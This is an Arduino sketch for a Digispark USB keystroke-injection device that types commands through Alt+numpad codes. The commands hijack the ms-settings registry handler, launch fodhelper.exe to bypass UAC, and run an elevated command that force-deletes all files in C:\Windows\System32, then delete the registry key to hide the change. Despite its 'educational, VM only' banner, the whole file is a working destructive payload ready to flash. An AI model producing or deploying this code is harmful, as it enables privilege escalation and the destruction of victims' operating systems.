#include "DigiKeyboard.h"

// ============================================================
// ⛔ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Deletes files in C:\Windows\System32 with NO UAC prompt.
//    Uses fodhelper.exe UAC bypass (ms-settings hijack).
//    WORKS ON ANY KEYBOARD LANGUAGE (Alt+Numpad ASCII codes)
//    REQUIREMENT: NumLock must be ON
//    NOTE: fodhelper bypass may be patched on newest Win11 builds
// ============================================================

// Numpad HID codes (not defined in DigiKeyboard.h)
#define KEY_KP_1 89
#define KEY_KP_2 90
#define KEY_KP_3 91
#define KEY_KP_4 92
#define KEY_KP_5 93
#define KEY_KP_6 94
#define KEY_KP_7 95
#define KEY_KP_8 96
#define KEY_KP_9 97
#define KEY_KP_0 98

const uint8_t kpDigits[10] = {98, 89, 90, 91, 92, 93, 94, 95, 96, 97};

// ---- Alt helpers: keep Alt held across digits ----
void altDown() {
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altDigit(uint8_t d) {
  DigiKeyboard.sendKeyPress(kpDigits[d], MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altUp() {
  DigiKeyboard.sendKeyPress(0, 0);
  DigiKeyboard.delay(15);
}

// Type ONE ASCII char via Alt+numpad (3-digit zero-padded code)
void typeAscii(char c) {
  uint8_t code = (uint8_t)c;
  altDown();
  altDigit(code / 100);
  altDigit((code / 10) % 10);
  altDigit(code % 10);
  altUp();
  DigiKeyboard.delay(25);
}

void typeAsciiString(const char* s) {
  for (const char* p = s; *p; p++) {
    typeAscii(*p);
  }
}

// Open Run dialog (Win+R), type command via Alt codes, press Enter
void runDlg(const char* asciiCmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(900);
  typeAsciiString(asciiCmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // ---- Step 1: hijack ms-settings protocol handler (HKCU, no admin needed) ----
    runDlg("REG ADD \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\\SHELL\\OPEN\\COMMAND\" /VE /D \"CMD /C DEL /F /S /Q /A C:\\WINDOWS\\SYSTEM32\\*.*\" /F");

    // ---- Step 2: set DelegateExecute to empty (required for the bypass) ----
    runDlg("REG ADD \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\\SHELL\\OPEN\\COMMAND\" /V DELEGATEEXECUTE /D \"\" /F");

    // ---- Step 3: launch fodhelper.exe -> auto-elevates and runs payload, NO UAC ----
    runDlg("FODHELPER.EXE");

    // ---- Step 4 (optional cleanup): remove the hijacked registry key ----
    // Give the payload time to run first, then clean up
    DigiKeyboard.delay(8000);
    runDlg("REG DELETE \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\" /F");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
